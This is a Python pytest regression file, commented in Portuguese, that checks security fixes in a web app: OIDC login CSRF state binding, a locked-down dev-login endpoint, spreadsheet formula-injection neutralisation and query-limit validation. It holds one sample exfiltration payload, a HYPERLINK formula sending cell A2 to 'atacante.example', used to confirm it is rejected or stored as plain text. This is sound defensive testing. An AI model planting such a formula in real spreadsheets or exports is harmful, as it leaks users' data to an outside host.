"""Regressões da revisão de rotas: login CSRF, dev-login, formula injection e limites."""

from __future__ import annotations

from collections.abc import AsyncIterator
from datetime import date
from io import BytesIO
from urllib.parse import parse_qs, urlparse

import httpx
import pytest
from openpyxl import Workbook, load_workbook
from pydantic import ValidationError
from sqlalchemy import create_engine
from sqlalchemy.orm import Session, sessionmaker
from sqlalchemy.pool import StaticPool

from app.config.constants import OIDC_STATE_COOKIE_NAME
from app.config.settings import Settings, get_settings
from app.domain.enums import UserRole
from app.domain.exceptions import DomainError, UnauthorizedError
from app.domain.schemas import SystemSettingsUpdate
from app.domain.spreadsheet_safety import neutralize_formula
from app.integrations.excel_writeback import apply_writeback_to_workbook_bytes
from app.main import create_app
from app.repositories import session_repository, user_repository
from app.repositories.database import get_db_session
from app.repositories.orm_models import Base
from app.services import auth_service, settings_service

FORMULA_PAYLOAD = '=HYPERLINK("https://atacante.example/?"&A2,"clique")'


@pytest.fixture()
async def api_client(test_settings: Settings) -> AsyncIterator[tuple[httpx.AsyncClient, sessionmaker]]:
    engine = create_engine(
        "sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool, future=True
    )
    Base.metadata.create_all(bind=engine)
    session_factory = sessionmaker(bind=engine, autoflush=False, autocommit=False)

    def override_db():
        with session_factory() as s:
            yield s

    app = create_app(settings=test_settings, init_db=False)
    app.dependency_overrides[get_db_session] = override_db
    app.dependency_overrides[get_settings] = lambda: test_settings
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://testserver"
    ) as client:
        yield client, session_factory


# --- Login CSRF (state OIDC vinculado ao navegador) ------------------------------------------


@pytest.mark.asyncio
async def test_login_sets_state_cookie_matching_authorize_url(api_client) -> None:
    client, _ = api_client

    res = await client.get("/api/auth/login")

    assert res.status_code == 302
    state_in_url = parse_qs(urlparse(res.headers["location"]).query)["state"][0]
    assert res.cookies.get(OIDC_STATE_COOKIE_NAME) == state_in_url


@pytest.mark.parametrize("browser_state", [None, "state-de-outro-navegador"])
def test_callback_rejects_state_not_issued_to_this_browser(
    db_session: Session, test_settings: Settings, browser_state: str | None
) -> None:
    _, state = auth_service.start_entra_login(db_session, test_settings)

    with pytest.raises(UnauthorizedError):
        auth_service.complete_entra_callback(
            db_session,
            test_settings,
            code="code-do-atacante",
            state=state,
            browser_state=browser_state,
            ip_address=None,
            user_agent=None,
        )

    # O state legítimo não é consumido pela tentativa recusada.
    assert session_repository.pop_oidc_state(db_session, state) is not None


# --- dev-login ----------------------------------------------------------------------------


def test_dev_login_disabled_by_default() -> None:
    assert Settings(_env_file=None).dev_local_auth_enabled is False


def test_dev_login_cannot_be_enabled_in_staging() -> None:
    with pytest.raises(ValidationError, match="DEV_LOCAL_AUTH_ENABLED"):
        Settings(_env_file=None, app_env="staging", dev_local_auth_enabled=True)


@pytest.mark.asyncio
async def test_dev_login_does_not_change_existing_user_role(api_client) -> None:
    client, session_factory = api_client
    with session_factory() as s:
        user_repository.create_or_update_user(
            s, email="chefe@empresa.com.br", name="Chefe", role=UserRole.VISUALIZADOR, active=True
        )
        s.commit()

    res = await client.post(
        "/api/auth/dev-login", json={"email": "chefe@empresa.com.br", "role": "ADMIN"}
    )

    assert res.status_code == 200
    assert res.json()["user"]["role"] == UserRole.VISUALIZADOR.value


# --- CSV / Formula Injection --------------------------------------------------------------


@pytest.mark.parametrize("payload", ["=1+1", "+1", "-1", "@SUM(A1)", "\tx", "\rx"])
def test_neutralize_formula_prefixes_dangerous_values(payload: str) -> None:
    assert neutralize_formula(payload) == f"'{payload}"


def test_neutralize_formula_keeps_regular_text() -> None:
    assert neutralize_formula("Cliente Exemplo LTDA") == "Cliente Exemplo LTDA"


def test_settings_reject_formula_as_target_status(db_session: Session) -> None:
    actor = user_repository.create_or_update_user(
        db_session, email="coord@empresa.com.br", name="Coord", role=UserRole.COORDENADOR, active=True
    )

    with pytest.raises(DomainError):
        settings_service.update_settings(
            db_session,
            payload=SystemSettingsUpdate(target_finalized_status=FORMULA_PAYLOAD),
            actor=actor,
            ip_address=None,
        )


def test_writeback_stores_status_as_text_not_formula() -> None:
    wb = Workbook()
    ws = wb.active
    ws.title = "Controle Implantação"
    ws.append(["CNPJ", "Pedido", "Produto", "Status", "Data Tombamento"])
    ws.append(["11.222.333/0001-81", "P-1", "CIOT", "Pendente", None])
    buffer = BytesIO()
    wb.save(buffer)

    updated, _ = apply_writeback_to_workbook_bytes(
        buffer.getvalue(),
        sheet_name="Controle Implantação",
        cnpj_normalized="11222333000181",
        order_number="P-1",
        product="CIOT",
        target_status=FORMULA_PAYLOAD,
        fill_handoff_date=False,
        handoff_date=date(2026, 12, 3),
    )

    cell = load_workbook(BytesIO(updated))["Controle Implantação"]["D2"]
    assert cell.data_type == "s"
    assert cell.value == FORMULA_PAYLOAD


# --- Limites de consulta ------------------------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize("path", ["/api/audit-logs", "/api/batches/dispatches"])
async def test_negative_limit_is_validation_error(api_client, path: str) -> None:
    client, _ = api_client
    await client.post("/api/auth/dev-login", json={"email": "viewer@empresa.com.br", "role": "VISUALIZADOR"})

    res = await client.get(path, params={"limit": -1})

    assert res.status_code == 422

